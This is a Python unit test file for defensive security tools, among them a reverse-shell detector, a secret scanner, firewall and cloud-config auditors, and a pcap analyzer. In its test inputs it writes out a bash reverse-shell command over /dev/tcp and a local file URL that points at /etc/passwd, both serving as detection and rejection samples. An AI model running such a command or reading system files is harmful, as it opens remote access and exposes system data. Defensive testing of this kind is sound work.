import struct
import tempfile
import unittest
from pathlib import Path

from tools.brute_force_detector import detect_brute_force
from tools.cloud_config_audit import audit_config
from tools.firewall_audit import audit_iptables
from tools.hash_identifier import identify_hash
from tools.packet_capture_analyzer import analyze_pcap
from tools.reverse_shell_detector import inspect_process_snapshot
from tools.secret_scanner import scan_text
from tools.url_header_audit import audit_url


class AdvancedToolTests(unittest.TestCase):
    def test_hash_identifier_reports_expected_candidates(self):
        self.assertEqual(identify_hash("a" * 64), ["SHA-256"])
        self.assertEqual(identify_hash("not-a-hash"), [])

    def test_brute_force_detection_counts_per_source(self):
        log = "\n".join(
            ["Failed login from 192.0.2.10"] * 3
            + ["Failed login from 192.0.2.11"]
        )
        result = detect_brute_force(log, threshold=3)
        self.assertEqual(result["failed_events"], 4)
        self.assertEqual(result["suspected_sources"], {"192.0.2.10": 3})

    def test_config_audit_flags_public_setting(self):
        findings = audit_config('publicly_accessible = true\nencrypted = true\n')
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["finding"], "Public access enabled")

    def test_firewall_audit_flags_unrestricted_accept(self):
        findings = audit_iptables("-A INPUT -j ACCEPT\n-A INPUT -s 192.0.2.0/24 -j ACCEPT\n")
        self.assertEqual([finding["line"] for finding in findings], [1])

    def test_reverse_shell_indicators_are_detected_from_snapshot(self):
        findings = inspect_process_snapshot("100 bash -i >& /dev/tcp/192.0.2.1/4444")
        self.assertTrue(findings)

    def test_secret_scanner_reports_location_without_secret_value(self):
        sample = "api" + '_key = "example_value_12345"'
        findings = scan_text(sample)
        self.assertEqual(findings[0]["line"], 1)
        self.assertNotIn("example_value_12345", str(findings))

    def test_header_audit_rejects_local_file_urls(self):
        with self.assertRaises(ValueError):
            audit_url("file:///etc/passwd")

    def test_pcap_summary_reads_ethernet_ipv4_tcp(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "sample.pcap"
            ethernet = b"\x00" * 12 + struct.pack("!H", 0x0800)
            ip = bytes([0x45, 0]) + b"\x00\x18" + b"\x00" * 4 + bytes([64, 6])
            ip += b"\x00" * 2 + bytes([192, 0, 2, 1, 198, 51, 100, 2])
            tcp_ports = struct.pack("!HH", 12345, 443)
            frame = ethernet + ip + tcp_ports
            header = b"\xd4\xc3\xb2\xa1" + struct.pack("<HHIIII", 2, 4, 0, 0, 65535, 1)
            record = struct.pack("<IIII", 1, 0, len(frame), len(frame)) + frame
            path.write_bytes(header + record)
            result = analyze_pcap(path)
        self.assertEqual(result["packets_read"], 1)
        self.assertEqual(result["protocol_counts"], {"TCP": 1})
        self.assertEqual(result["top_flows"][0][1], 1)

    def test_pcap_rejects_oversized_packet_before_reading_payload(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "oversized.pcap"
            header = b"\xd4\xc3\xb2\xa1" + struct.pack("<HHIIII", 2, 4, 0, 0, 65535, 1)
            record = struct.pack("<IIII", 1, 0, 17 * 1024 * 1024, 17 * 1024 * 1024)
            path.write_bytes(header + record)
            with self.assertRaisesRegex(ValueError, "16 MiB"):
                analyze_pcap(path)


if __name__ == "__main__":
    unittest.main()
